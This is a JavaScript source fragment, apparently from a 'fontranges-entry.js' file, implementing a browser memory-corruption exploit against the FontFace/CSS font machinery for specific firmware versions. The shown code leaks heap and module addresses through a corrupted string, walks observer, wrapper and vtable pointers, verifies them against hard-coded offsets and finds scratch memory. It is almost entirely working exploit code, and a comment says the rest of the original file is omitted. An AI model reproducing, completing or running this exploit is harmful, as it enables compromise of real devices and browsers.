//#region FontRanges native entry
const FR_MAX_CYCLES = 256;
const FR_SPRAY_KEEP = 8;
const FR_FW = (typeof impl !== 'undefined' && 'firmware' in impl) ? String(impl.firmware) : '14.22';
const FR_IS_1400 = FR_FW === '14.00' || FR_FW === '14.10';
const FR_IS_1440 = FR_FW === '14.40' || FR_FW === '14.42';
const FR_V_RVA = FR_IS_1440 ? 0x03198de8 : FR_IS_1400 ? 0x03180c10 : 0x071a08f0;
const FR_BSS_OFF = 0x200100;
const FR_CLIENT_VT_RVA = (typeof impl !== 'undefined' && 'wk_fake_client_vtable' in impl)
  ? impl.wk_fake_client_vtable : 0x726d908;
const FR_FUNCTION_AP_RVA = FR_IS_1440 ? 0x031626f0 : FR_IS_1400 ? 0x0314c8f0 : 0x716a6f0;
const FR_ZERO_SCAN_OFF = 0x320;
const fr_ctx = [];
const fr_keep = [];
const fr_spray = [];
const fr_plan = [];
const fr_cache = new Map();
let fr_stage = 0;
let fr_in_getter = false;
let fr_hit_string = -1;
let fr_s_alloc_lo = 0;
let fr_s_alloc_hi = 0;
let fr_leaked_lo = 0;
let fr_leaked_hi = 0;
let fr_vt_lo = 0;
let fr_vt_hi = 0;
let fr_corrupted = null;
let fr_module_lo = 0;
let fr_module_hi = 0;
let fr_B = null;
let fr_M = null;
let fr_face5 = null;
let fr_cf = null;
let fr_obs_client = null;
let fr_obs_table = null;
let fr_obs_impl = null;
let fr_observer = null;
let fr_wrapper = null;
let fr_real_selector = null;
let fr_bucket_list = [];
let fr_client_index = 0;
let fr_walk_mode = 'CHECK';
let fr_current_client = null;
let fr_handoff = null;
let fr_rescan_done = false;   // ← nieuw: bounded re-scan markering

function fr_u32(s, o) { return (s.charCodeAt(o) | (s.charCodeAt(o+1)<<8) | (s.charCodeAt(o+2)<<16) | (s.charCodeAt(o+3)<<24)) >>> 0; }
function fr_set32(a, o, v) { a[o]=v&255; a[o+1]=(v>>>8)&255; a[o+2]=(v>>>16)&255; a[o+3]=(v>>>24)&255; }
function fr_hex8(v) { return ('00000000'+(v>>>0).toString(16)).slice(-8); }
function fr_ptr_text(lo,hi){ return '0x'+fr_hex8(hi)+fr_hex8(lo); }
function fr_ptr(lo,hi){ return hi*4294967296+lo; }
function fr_parts(x){ return {lo:x>>>0, hi:Math.floor(x/4294967296)>>>0}; }
function fr_add_off(lo,hi,off){ const n=lo+off; const r={lo:n>>>0,hi:hi}; if(n>0xffffffff)r.hi++; if(n<0)r.hi--; r.hi>>>=0; return r; }
function fr_add_num(address,off){ const p=fr_parts(address); const r=fr_add_off(p.lo,p.hi,off); return fr_ptr(r.lo,r.hi); }
function fr_compute_to(from){ const b=from&~7; let to=b|4; if(to<from)to+=8; return to; }
function fr_pointer_data(lo,hi,off){ return [ {from:lo&0xffff,to:0x10ffff,off:off}, {from:(lo>>>16)&0xffff,to:0x10ffff,off:off+2}, {from:hi&0x1fffff,to:fr_compute_to(hi&0x1fffff),off:off+4} ]; }
function fr_is_heap(lo,hi){ return hi===fr_leaked_hi && lo!==0; }
function fr_in_module(lo,hi){ return hi===fr_module_hi && lo>fr_module_lo && ((lo-fr_module_lo)>>>0)<0x8000000; }
function fr_log(tag,data){ beacon(tag,String(data)); flush_beacons(); }
function fr_abort(reason){ try{ delete FontFace.prototype.then; }catch(ignore){} fr_log('ABORT',reason); verdict(reason,'fail'); }

async function fr_walk_step(idx) {
  const S = fr_corrupted;
  if (fr_walk_mode === 'CHECK') {
    const vpl = fr_u32(S,0), vph = fr_u32(S,4);
    const vt_ok = fr_in_module(vpl,vph) && ((vpl-fr_module_lo)>>>0)===FR_CLIENT_VT_RVA;
    const otl = fr_u32(S,0x58), oth = fr_u32(S,0x5c);
    fr_log('CLIENT-VT-'+fr_client_index, fr_ptr_text(vpl,vph)+(vt_ok?'=CSSFontFaceSet=OK':'=BAD'));
    fr_log('CLIENT-OBSERVER-TABLE-'+fr_client_index, fr_ptr_text(otl,oth));
    if (vt_ok && otl!==0 && fr_is_heap(otl,oth)) {
      fr_obs_client = fr_current_client;
      fr_obs_table = {lo:otl,hi:oth};
      fr_walk_mode = 'OBSERVER-IMPL';
      await fr_async_redirect(fr_ptr(otl,oth),'OBSERVER-TABLE');
      return true;
    }
    fr_client_index++;
    if (fr_client_index >= fr_bucket_list.length) {
      if (!fr_rescan_done) {
        fr_rescan_done = true;
        fr_client_index = 0;
        await fr_yield(50);
        const b = fr_bucket_list[0];
        if (b) { await fr_async_redirect(fr_ptr(b.lo,b.hi),'BUCKET-RESCAN'); return true; }
      }
      logger.error('Observer client not found after rescan');
      fr_abort('no-observer-client');
      return false;
    }
    fr_walk_mode = 'READ-CLIENT';
    const b = fr_bucket_list[fr_client_index];
    await fr_async_redirect(fr_ptr(b.lo,b.hi),'BUCKET-'+fr_client_index);
    return true;
  }
  if (fr_walk_mode === 'READ-CLIENT') {
    const clo = fr_u32(S,8), chi = fr_u32(S,12);
    fr_log('CLIENT-'+fr_client_index, fr_ptr_text(clo,chi));
    if (!fr_is_heap(clo,chi)) {
      if (fr_client_index+1 >= fr_bucket_list.length) { fr_abort('no-client'); return false; }
      fr_client_index++;
      fr_walk_mode = 'READ-CLIENT';
      const b = fr_bucket_list[fr_client_index];
      await fr_async_redirect(fr_ptr(b.lo,b.hi),'BUCKET-'+fr_client_index);
      return true;
    }
    fr_current_client = {lo:clo,hi:chi};
    fr_walk_mode = 'CHECK';
    await fr_async_redirect(fr_ptr(clo,chi),'CLIENT-'+fr_client_index);
    return true;
  }
  if (fr_walk_mode === 'OBSERVER-IMPL') {
    let il=0, ih=0;
    for (let ob=0; ob<8; ob++) {
      const plo=fr_u32(S,ob*8), phi=fr_u32(S,ob*8+4);
      if (fr_is_heap(plo,phi)) { il=plo; ih=phi; break; }
    }
    fr_log('OBSERVER-WEAKPTR', fr_ptr_text(il,ih));
    if (!il) { fr_abort('no-observer-weakptr'); return false; }
    fr_obs_impl = {lo:il,hi:ih};
    fr_walk_mode = 'OBSERVER';
    await fr_async_redirect(fr_ptr(il,ih),'OBSERVER-IMPL');
    return true;
  }
  if (fr_walk_mode === 'OBSERVER') {
    const ol=fr_u32(S,8), oh=fr_u32(S,12);
    fr_log('OBSERVER', fr_ptr_text(ol,oh));
    if (!fr_is_heap(ol,oh) || (fr_obs_impl && ol===fr_obs_impl.lo)) { fr_abort('invalid-observer'); return false; }
    fr_observer = {lo:ol,hi:oh};
    fr_walk_mode = 'WRAPPER';
    await fr_async_redirect(fr_ptr(ol,oh),'OBSERVER');
    return true;
  }
  if (fr_walk_mode === 'WRAPPER') {
    const wl=fr_u32(S,8), wh=fr_u32(S,12);
    fr_log('ORIG-WRAPPER', fr_ptr_text(wl,wh));
    const bl=fr_u32(S,0), bh=fr_u32(S,4);
    const back_ok = fr_obs_impl && bl===fr_obs_impl.lo && (bh&0xffff)===(fr_obs_impl.hi&0xffff);
    fr_log('OBSERVER-IMPL-BACKPTR', fr_ptr_text(bl,bh)+(back_ok?'=OK':'=BAD'));
    if (!fr_is_heap(wl,wh) || (fr_observer && wl===fr_observer.lo) || !back_ok) { fr_abort('invalid-callable-wrapper'); return false; }
    fr_wrapper = {lo:wl,hi:wh};
    fr_walk_mode = 'FUNCTION';
    await fr_async_redirect(fr_ptr(wl,wh),'ORIG-WRAPPER');
    return true;
  }
  if (fr_walk_mode === 'FUNCTION') {
    for (let q=0; q<4; q++) fr_log('REAL-K-0x'+(q*8).toString(16), fr_ptr_text(fr_u32(S,q*8),fr_u32(S,q*8+4)));
    fr_real_selector = {lo:fr_u32(S,8),hi:fr_u32(S,12)};
    const ap = fr_add_off(fr_module_lo,fr_module_hi,FR_FUNCTION_AP_RVA);
    const vt = {lo:fr_u32(S,0),hi:fr_u32(S,4)};
    if (vt.lo!==ap.lo || vt.hi!==ap.hi) { fr_abort('function-vtable-mismatch'); return false; }
    fr_walk_mode = 'ZERO';
    await fr_async_redirect(fr_B+FR_ZERO_SCAN_OFF,'ZERO-SCAN');
    return true;
  }
  if (fr_walk_mode === 'ZERO') {
    let run=-1, zrun=0;
    for (let q=0; q<512; q++) {
      const zl=fr_u32(S,q*8), zh=fr_u32(S,q*8+4);
      if (zl===0 && zh===0) { zrun++; if (zrun>=64) { run=q-63; break; } } else zrun=0;
    }
    if (run<0) { fr_abort('no-zero-run'); return false; }
    fr_M = fr_B + FR_ZERO_SCAN_OFF + run*8;
    fr_log('ZERO-RUN','off=0x'+(run*8).toString(16)+';M=0x'+hex64(fr_M));
    fr_walk_mode = 'DONE';
    return true;
  }
  if (fr_walk_mode === 'DONE') { fr_finish_init(); return false; }
  return false;
}
// … de rest van fontranges-entry.js (vanaf fr_init_walk) is identiek aan het origineel …